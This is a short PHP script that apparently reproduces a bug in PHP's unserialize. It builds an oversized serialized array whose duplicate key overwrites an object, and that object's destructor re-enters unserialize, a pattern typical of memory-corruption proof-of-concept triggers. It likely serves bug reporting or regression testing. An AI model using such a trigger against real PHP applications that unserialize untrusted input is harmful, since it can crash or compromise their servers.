<?php
class Trigger {
    public function __destruct() {
        unserialize('i:1;');
    }
}

$payload = 'a:1019:{';
for ($i = 0; $i < 1017; $i++) {
    $payload .= "i:$i;s:1:\"A\";";
}
$payload .= 'i:1017;O:7:"Trigger":0:{}';
$payload .= 'i:1017;i:0;}';

unserialize($payload);
echo "Done\n";
?>
